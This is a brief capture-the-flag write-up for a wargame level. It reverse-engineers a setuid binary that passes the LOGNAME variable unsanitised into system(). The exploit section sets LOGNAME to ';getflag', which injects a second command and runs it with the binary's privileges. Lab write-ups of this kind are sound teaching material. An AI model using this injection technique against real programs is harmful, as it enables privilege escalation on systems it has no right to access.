# Level 07

### Enumeration
As usual, we start by enumerating the files in the current user root directory.
We can see a binary named `level07`, by running `strings` command we see that the program
is using the `getenv` function, looks promising.
Let's see further by running `ghidra` and reverse.

``` C
int main(int argc,char **argv,char **envp)

{
  char *pcVar1;
  int iVar2;
  char *buffer;
  gid_t gid;
  uid_t uid;
  char *local_1c;
  __gid_t local_18;
  __uid_t local_14;
  
  local_18 = getegid();
  local_14 = geteuid();
  setresgid(local_18,local_18,local_18);
  setresuid(local_14,local_14,local_14);
  local_1c = (char *)0x0;
  pcVar1 = getenv("LOGNAME");
  asprintf(&local_1c,"/bin/echo %s ",pcVar1);
  iVar2 = system(local_1c);
  return iVar2;
}
```
this program gets `LOGNAME` and put it in the function asprinf that makes sentence(in here, it will be a command).
and then it call system.
whatever we put, that will be called by this program. 

### Exploit

We change the `LOGNAME` variable that is being used by the `system` function called in the program
with the following command `export LOGNAME=";getflag"` and then we run the program again `./level07`
and voilà.
